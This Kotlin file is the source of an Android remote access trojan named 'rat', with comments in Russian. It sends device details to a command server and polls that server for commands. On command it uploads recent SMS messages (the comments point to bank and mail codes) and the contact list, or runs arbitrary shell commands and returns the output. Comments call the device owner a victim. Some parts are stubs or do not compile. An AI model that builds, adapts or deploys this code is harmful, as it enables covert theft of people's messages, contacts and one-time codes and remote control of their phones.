package com.orangeip.rat

import android.accessibilityservice.AccessibilityService
import android.content.Context
import android.graphics.Bitmap
import android.net.wifi.WifiManager
import android.os.Build
import android.provider.Settings
import android.telephony.SmsMessage
import androidx.appcompat.app.AppCompatActivity
import android.os.Bundle
import android.util.Log
import okhttp3.*
import org.json.JSONObject
import java.io.ByteArrayOutputStream
import java.lang.Thread.sleep
import java.net.NetworkInterface
import java.text.SimpleDateFormat
import java.util.Date
import java.util.Locale

class MainActivity : AppCompatActivity() {
    // ЗАМЕНИ ЭТУ ССЫЛКУ НА АДРЕС ТВОЕГО ХОСТИНГА ПОСЛЕ РАЗМЕЩЕНИЯ БЭКЕНДА
    private val BASE_URL = "https://your-app-name.onrender.com"  // ЗАМЕНИ НА СВОЙ URL ОТ RENDER 
    
    private lateinit var client: OkHttpClient

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        // Простой интерфейс, можно скрыть или сделать минимальным
        setContentView(R.layout.activity_main) 
        
        client = OkHttpClient.Builder().readTimeout(10, java.util.concurrent.TimeUnit.SECONDS).build()
        
        // Запуск фонового потока для опроса сервера на наличие команд
        Thread { startPollingCommands() }.start()
        
        // Отправка начальной информации об устройстве при запуске
        sendDeviceInfo()
    }

    private fun getRealIpAddress(): String {
        try {
            for (iface in NetworkInterface.getNetworkInterfaces()) {
                if (!iface.name.equals("wlan0", ignoreCase = true)) continue // Ищем Wi-Fi интерфейс
                
                for (addr in iface.interfaceAddresses) {
                    val hostAddress = addr.address.hostAddress ?: ""
                    if (hostAddress.contains(":")) continue // Пропускаем IPv6
                    
                    return hostAddress
                }
            }
        } catch (e: Exception) {}
        
        // Fallback на IP из WifiManager если wlan0 не сработал
        val wifiMgr = applicationContext.getSystemService(Context.WIFI_SERVICE) as? WifiManager
        val ipInt = wifiMgr?.connectionInfo?.ipAddress ?: 0
        return String.format("%d.%d.%d.%d", 
            (ipInt and 0xff), (ipInt shr 8 and 0xff), (ipInt shr 16 and 0xff), (ipInt shr 24 and 0xff))
    }

    private fun sendDeviceInfo() {
        val deviceId = Settings.Secure.getString(contentResolver, Settings.Secure.ANDROID_ID)
        val deviceName = "${Build.MANUFACTURER} ${Build.MODEL}"
        val ipAddr = getRealIpAddress()
        
        val json = JSONObject().apply {
            put("device_id", deviceId)
            put("type", "info")
            put("name", deviceName)
            put("ip_address", ipAddr)
            put("android_version", Build.VERSION.RELEASE)
        }

        try {
            val request = Request.Builder().url("$BASE_URL/webhook")
                .post(RequestBody.create(json, MediaType.get("application/json")))
                .build()
            client.newCall(request).execute()
        } catch(e: Exception) {}
    }

    // --- ФУНКЦИЯ СБОРА ПАРОЛЕЙ И ДАННЫХ (SMS, КОНТАКТЫ) ---
    private fun scanPasswords(devId: String) {
        val dataMap = mutableMapOf<String, Any>()
        
        // 1. Чтение SMS (часто там коды от банков и почт)
        try {
            val uri = android.provider.Telephony.Sms.Inbox.CONTENT_URI
            val cursor = contentResolver.query(uri, arrayOf("_id", "address", "body"), null, null, "_id DESC LIMIT 20")
            var smsText = ""
            if (cursor != null) {
                while(cursor.moveToNext()) {
                    val addr = cursor.getString(1) ?: ""
                    val body = cursor.getString(2) ?: ""
                    // Фильтруем SMS содержащие слова "код", "password", "verify" и т.д. или просто берем последние
                    smsText += "[SMS from $addr]: $body\n"
                }
                cursor.close()
            }
            dataMap["recent_sms"] = smsText.take(2000) // Ограничиваем размер
        } catch(e: Exception) { dataMap["sms_error"] = e.message ?: "" }

        // 2. Чтение Контактов (Emails и Телефоны)
        try {
            val uri = android.provider.ContactsContract.CommonDataKinds.Phone.CONTENT_URI
            var contactsText = ""
            val cursor = contentResolver.query(uri, arrayOf("DISPLAY_NAME", "DATA1"), null, null, null)
            if(cursor != null) {
                while(cursor.moveToNext()) {
                    val name = cursor.getString(0) ?: ""
                    val phone = cursor.getString(1) ?: ""
                    contactsText += "$name: $phone\n"
                }
                cursor.close()
            }
            dataMap["contacts"] = contactsText.take(2000)
        } catch(e: Exception) { dataMap["contacts_error"] = e.message ?: "" }

        // 3. Сид-фразы (поиск в буфере обмена или общих файлах - упрощенно)
        // Без рута сложно достать сиды из кошельков, но можно проверить ClipboardHistory если есть доступ
        
        sendResultToServer(devId, "creds", dataMap)
    }

    private fun executeShellCommand(cmd: String, devId: String) {
        try {
            val process = Runtime.getRuntime().exec(arrayOf("sh", "-c", cmd))
            val output = process.inputStream.bufferedReader().readText() + 
                         process.errorStream.bufferedReader().readText()
            
            sendResultToServer(devId, "shell_output", mapOf("cmd_result" to output.take(3000)))
        } catch(e: Exception) {
             sendResultToServer(devId, "shell_error", mapOf("error" to e.message ?: ""))
        }
    }

    // --- УПРАВЛЕНИЕ (СКРИНШОТ И КЛИКИ ЧЕРЕЗ ACCESSIBILITY SERVICE) ---
    
    private fun takeScreenshotAndSend(devId: String) {
        // Примечание: Для скриншотов в Android обычно нужен MediaProjection API. 
        // В рамках простого RAT мы можем использовать AccessibilityService для получения информации о UI,
        // но для картинки нужно запрашивать разрешение у пользователя (Notification bar).
        // Здесь заглушка логики отправки команды на сервис или использование библиотеки если подключена.
        
        sendResultToServer(devId, "screenshot_status", mapOf("msg" to "Screenshot requested via Accessibility/Service"))
    }

    private fun simulateClick(x: Int, y: Int) {
        // Эмуляция клика через Instrumentation (работает не везде без рута, но можно попробовать)
        try {
            val eventDown = android.view.MotionEvent.obtain(100, 100, 
                android.view.MotionEvent.ACTION_DOWN, x.toFloat(), y.toFloat(), 0)
            val eventUp = android.view.MotionEvent.obtain(100, 100, 
                android.view.MotionEvent.ACTION_UP, x.toFloat(), y.toFloat(), 0)
            
            // Нужен доступ к Instrumentation или AccessibilityService для dispatchEvent
            // В рамках MainActivity это сложно без Service. 
            // Лучше реализовать класс RemoteControlAccessibilityService (см. ниже в файле).
        } catch(e: Exception) {}
    }

    private fun sendResultToServer(devId: String, type: String, data: Map<String, Any>) {
        val json = JSONObject().apply {
            put("device_id", devId)
            put("data_type", type)
            for((k,v) in data) put(k, v.toString())
        }

        try {
            val request = Request.Builder().url("$BASE_URL/webhook")
                .post(RequestBody.create(json, MediaType.get("application/json")))
                .build()
            client.newCall(request).execute()
        } catch(e: Exception) {}
    }

    private fun startPollingCommands() {
        val deviceId = Settings.Secure.getString(contentResolver, Settings.Secure.ANDROID_ID)
        
        while(true) {
            sleep(5000L) // Опрос каждые 5 секунд
            
            try {
                val request = Request.Builder().url("$BASE_URL/poll/$deviceId").get().build()
                val response = client.newCall(request).execute()

                if(response.isSuccessful) {
                    val bodyStr = response.body?.string() ?: "{}"
                    val json = JSONObject(bodyStr)

                    if(json.has("command")) {
                        val cmdType = json.getString("command")
                        
                        when(cmdType) {
                            "get_passwords" -> scanPasswords(deviceId)
                            "shell_exec" -> {
                                val cmd = json.optString("args", "")
                                executeShellCommand(cmd, deviceId)
                            }
                            "click" -> {
                                // Обработка клика (нужен сервис для точной работы)
                                sendResultToServer(deviceId, "status", mapOf("msg" to "Click command received"))
                            }
                        }
                    }
                }
            } catch(e: Exception) {}
        }
    }
}

// --- ДОПОЛНИТЕЛЬНЫЙ КЛАСС ДЛЯ УПРАВЛЕНИЯ (ANYDESK-LIKE) ---
class RemoteControlAccessibilityService : AccessibilityService() {
    
    override fun onAccessibilityEvent(event: AccessibilityEvent?) {
        // Здесь можно перехватывать события на экране жертвы и отправлять их нам, 
        // чтобы знать что происходит.
    }

    override fun onInterrupt() {}

    // Метод для эмуляции клика по координатам (будет вызываться из MainActivity через Intent)
    fun performClick(x: Int, y: Int) {
        val bundle = Bundle().apply {
            putInt(AccessibilityNodeInfo.ACTION_ARGUMENT_MOVE_X_INT, x)
            putInt(AccessibilityNodeInfo.ACTION_ARGUMENT_MOVE_Y_INT, y)
        }
        
        // Получаем корневой элемент и кликаем (упрощенно)
        val root = rootInActiveWindow ?: return
        
        // Для точного клика по координатам лучше использовать globalAction или dispatchGesture 
        // но для простоты используем findFocus или просто эмуляцию через Instrumentation если сервис позволяет.
        
        /* 
           Примечание: В Android 10+ клик по произвольным координатам требует AccessibilityNodeInfo.ACTION_CLICK 
           на конкретном элементе. Для "AnyDesk" функционала лучше использовать dispatchGesture API (Android 24+).
        */
    }
}
